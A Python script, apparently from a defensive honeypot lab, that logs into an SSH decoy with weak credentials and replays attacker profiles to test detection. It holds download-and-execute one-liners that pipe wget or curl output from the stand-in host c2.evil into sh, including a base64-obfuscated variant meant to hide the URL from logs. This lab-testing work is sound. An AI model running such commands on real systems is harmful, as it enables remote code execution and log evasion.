#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Atacante de teste do lab: entra por SSH na isca (IP_101:2222) com um de dois perfis.
Lab defensivo: nao ha payload. O "download-e-execucao" usa o dominio inexistente c2.evil
(mapeado na isca para 192.0.2.1, TEST-NET-1, que nao responde): o wget/curl nunca baixa nada.

Perfil A (reconhecimento e persistencia): admin/admin, sessao interativa, os comandos de
  atacante-a-comandos.txt (mesma pasta), um por vez.
Perfil B (destrutivo): root/123456, whoami e logo em seguida o download-e-execucao:
  --variante wget      wget -qO- http://c2.evil/bot.sh | sh
  --variante curl      curl -s http://c2.evil/bot.sh | sh
  --variante ofuscada  echo <base64 do comando wget> | base64 -d | sh
Toda sessao comeca com "/bin/echo hp-ataque=<perfil>-<id>": um processo real, que o Tetragon registra
e que separa as execucoes nos logs (docs/TESTES.md, "Como diferenciar os atacantes").

Uso (na maquina atacante):
  python3 atacante.py --perfil A
  python3 atacante.py --perfil B --variante ofuscada
  python3 atacante.py --perfil B --variante wget --repeticoes 10
Saida: uma linha por comando na tela e, em JSON Lines, em ~/atacante-saida.jsonl (nunca grava a senha).
Alvo: IP_101 da variavel de ambiente ou do lab.env (pasta do script, ~/lab.env ou /root/lab.env).
"""
import argparse, json, os, re, select, socket, sys, time
import paramiko

PORT = 2222
CRED = {"A": ("admin", "admin"), "B": ("root", "123456")}  # credenciais da ISCA: fracas de proposito
URL = "http://c2.evil/bot.sh"
DOWNLOAD = {
    "wget": "wget -qO- %s | sh" % URL,
    "curl": "curl -s %s | sh" % URL,
    # base64 de "wget -qO- http://c2.evil/bot.sh | sh": o log do sshd e o historico nao mostram a URL
    "ofuscada": "echo d2dldCAtcU8tIGh0dHA6Ly9jMi5ldmlsL2JvdC5zaCB8IHNo | base64 -d | sh",
}


def ip_isca():
    ip = os.environ.get("IP_101", "")
    if not ip:
        aqui = os.path.dirname(os.path.abspath(__file__))
        for arq in (os.path.join(aqui, "lab.env"), os.path.expanduser("~/lab.env"), "/root/lab.env"):
            try:
                for linha in open(arq, encoding="utf-8"):
                    linha = linha.split("#", 1)[0].strip()
                    if linha.startswith("IP_101="):
                        ip = linha.split("=", 1)[1].strip()
            except OSError:
                continue
            if ip:
                break
    if not ip or "EDITE_AQUI" in ip:
        sys.exit("defina IP_101 no lab.env (ou na variavel de ambiente IP_101)")
    return ip


def now():
    return time.time()


def jrec(fh, **kw):
    fh.write(json.dumps(kw, ensure_ascii=False) + "\n")
    fh.flush()


def tela(rotulo, idx, cmd, caiu, st, dt):
    estado = "SESSAO CAIU" if caiu else ("rc=%s" % st if st is not None else "sem resposta")
    print("[%s] %2s %-60.60s %s (%.2f s)" % (rotulo, idx, cmd, estado, dt), flush=True)


def conectar(host, user, pw, timeout=12):
    c = paramiko.SSHClient()
    c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    c.connect(host, port=PORT, username=user, password=pw,
              timeout=timeout, auth_timeout=timeout, banner_timeout=timeout,
              allow_agent=False, look_for_keys=False)
    return c


def ativa(c):
    t = c.get_transport()
    return bool(t and t.is_active())


# ---- modo exec: um canal por comando, com exit status proprio ----
def run_exec(c, cmd, timeout=15):
    t0 = now(); caiu = False; status = None; out = b""
    try:
        _, stdout, _ = c.exec_command(cmd, timeout=timeout, get_pty=False)
        chan = stdout.channel
        while True:
            if chan.recv_ready():
                out += chan.recv(65536); continue
            if chan.exit_status_ready() or chan.closed or chan.eof_received or now() - t0 > timeout:
                break
            time.sleep(0.01)
        while chan.recv_ready():
            out += chan.recv(65536)
        if chan.exit_status_ready():
            status = chan.recv_exit_status()
    except (paramiko.SSHException, EOFError, socket.error, OSError) as e:
        caiu = True
        out += ("<excecao: %s: %s>" % (type(e).__name__, e)).encode()
    t1 = now()
    if not ativa(c):
        caiu = True
    return t0, t1, caiu, status, out.decode("utf-8", "replace")


# ---- modo shell: uma sessao interativa, comandos com sentinela ----
def shell_cmd(chan, cmd, idx, timeout=15):
    sent = "__FIM_%d__" % idx
    t0 = now(); caiu = False; status = None; buf = ""
    try:
        chan.send(cmd + "; echo %s$?\n" % sent)
    except (paramiko.SSHException, socket.error, OSError) as e:
        return t0, now(), True, None, "<excecao no envio: %s>" % e
    while True:
        r, _, _ = select.select([chan], [], [], 0.2)
        if chan in r:
            try:
                chunk = chan.recv(65536)
            except (paramiko.SSHException, socket.error, OSError):
                caiu = True; break
            if chunk == b"":
                caiu = True; break
            buf += chunk.decode("utf-8", "replace")
            m = re.search(re.escape(sent) + r"(\d+)", buf)
            if m:
                status = int(m.group(1)); break
        if chan.closed or chan.eof_received:
            caiu = True; break
        if now() - t0 > timeout:
            break
    t1 = now()
    return t0, t1, caiu, status, re.sub(re.escape(sent) + r"\d*", "", buf)


def espera_fechamento(c, chan, timeout=6):
    # Espera a sessao cair (com o corte ligado, o respondedor mata o sshd). Mede o instante do fechamento.
    t0 = now()
    while now() - t0 < timeout:
        tr = c.get_transport()
        if not tr or not tr.is_active():
            return True, now()
        try:
            if chan is not None and chan.recv_ready() and chan.recv(4096) == b"":
                return True, now()
        except (paramiko.SSHException, socket.error, OSError):
            return True, now()
        time.sleep(0.005)
    return False, now()


def ler_lista(path):
    with open(path, encoding="utf-8") as f:
        return [s.strip() for s in f if s.strip() and not s.strip().startswith("#")]


def main():
    ap = argparse.ArgumentParser(description="Atacante de teste do lab (isca SSH na porta 2222)")
    ap.add_argument("--perfil", choices=["A", "B"], required=True)
    ap.add_argument("--variante", choices=["wget", "curl", "ofuscada"], default="wget",
                    help="perfil B: forma do download-e-execucao")
    ap.add_argument("--modo", choices=["shell", "exec"], default="shell",
                    help="shell = sessao interativa; exec = um comando por canal (perfil B)")
    ap.add_argument("--repeticoes", type=int, default=1)
    ap.add_argument("--intervalo", type=float, default=0.5)
    ap.add_argument("--lista", default=os.path.join(os.path.dirname(os.path.abspath(__file__)), "atacante-a-comandos.txt"))
    ap.add_argument("--saida", default=os.path.expanduser("~/atacante-saida.jsonl"))
    ap.add_argument("--id", default=time.strftime("%Y%m%d%H%M%S"), help="id da execucao (padrao: data e hora)")
    args = ap.parse_args()

    host = ip_isca()
    user, pw = CRED[args.perfil]
    fh = open(args.saida, "a", encoding="utf-8")
    jrec(fh, evento="inicio", perfil=args.perfil, variante=args.variante, modo=args.modo,
         repeticoes=args.repeticoes, intervalo=args.intervalo, id=args.id, alvo="%s:%d" % (host, PORT),
         usuario=user, t=round(now(), 6))
    print("alvo %s:%d, perfil %s (usuario %s), id %s" % (host, PORT, args.perfil, user, args.id), flush=True)

    for rep in range(1, args.repeticoes + 1):
        rotulo = "%s-%s" % (args.perfil, args.id) + ("-%d" % rep if args.repeticoes > 1 else "")
        marcador = "/bin/echo hp-ataque=%s" % rotulo
        t_con0 = now()
        try:
            c = conectar(host, user, pw)
        except Exception as e:  # noqa: BLE001
            jrec(fh, evento="falha_conexao", perfil=args.perfil, rep=rep, erro="%s: %s" % (type(e).__name__, e), t=round(now(), 6))
            print("[%s] falha na conexao: %s" % (rotulo, e), flush=True)
            time.sleep(args.intervalo); continue
        t_con1 = now()
        jrec(fh, evento="conectado", perfil=args.perfil, rep=rep, rotulo=rotulo, modo=args.modo,
             t_login=round(t_con1, 6), dt_login=round(t_con1 - t_con0, 6))

        def registra(idx, cmd, t0, t1, caiu, st, out, passo=None):
            jrec(fh, evento="cmd", perfil=args.perfil, rep=rep, rotulo=rotulo, modo=args.modo, passo=passo,
                 variante=(args.variante if args.perfil == "B" else None), idx=idx, cmd=cmd,
                 t_envio=round(t0, 6), t_resposta=round(t1, 6), dt=round(t1 - t0, 6),
                 sessao_caiu=caiu, exit_status=st, saida=out[:800])
            tela(rotulo, idx, cmd, caiu, st, t1 - t0)

        if args.perfil == "A" or args.modo == "shell":
            chan = c.invoke_shell(width=200, height=50)
            time.sleep(0.4)
            try:
                chan.recv(65536)
            except Exception:  # noqa: BLE001
                pass
            t0, t1, caiu, st, out = shell_cmd(chan, marcador, 0)
            registra(0, marcador, t0, t1, caiu, st, out, passo="marcador")
            if args.perfil == "A":
                for i, cmd in enumerate(ler_lista(args.lista), 1):
                    if caiu:
                        break
                    time.sleep(args.intervalo)
                    t0, t1, caiu, st, out = shell_cmd(chan, cmd, i)
                    registra(i, cmd, t0, t1, caiu, st, out)
            elif not caiu:
                t0, t1, caiu, st, out = shell_cmd(chan, "whoami", 1)
                registra(1, "whoami", t0, t1, caiu, st, out, passo="whoami")
                dl = DOWNLOAD[args.variante]
                t_env = now()
                try:
                    chan.send(dl + "\n")
                except (paramiko.SSHException, socket.error, OSError):
                    pass
                caiu, t_close = espera_fechamento(c, chan, timeout=6)
                registra(2, dl, t_env, t_close, caiu, None, "", passo="download")
        else:  # perfil B, modo exec
            t0, t1, caiu, st, out = run_exec(c, marcador)
            registra(0, marcador, t0, t1, caiu, st, out, passo="marcador")
            t0, t1, caiu, st, out = run_exec(c, "whoami")
            registra(1, "whoami", t0, t1, caiu, st, out, passo="whoami")
            dl = DOWNLOAD[args.variante]
            t_env = now(); chan = None
            try:
                _, stdout, _ = c.exec_command(dl, timeout=6, get_pty=False)
                chan = stdout.channel
            except (paramiko.SSHException, socket.error, OSError):
                pass
            caiu, t_close = espera_fechamento(c, chan, timeout=6)
            registra(2, dl, t_env, t_close, caiu, None, "", passo="download")
        try:
            c.close()
        except Exception:  # noqa: BLE001
            pass
        time.sleep(args.intervalo)

    jrec(fh, evento="fim", perfil=args.perfil, id=args.id, t=round(now(), 6))
    fh.close()
    print("fim; registro em %s" % args.saida, flush=True)


if __name__ == "__main__":
    main()
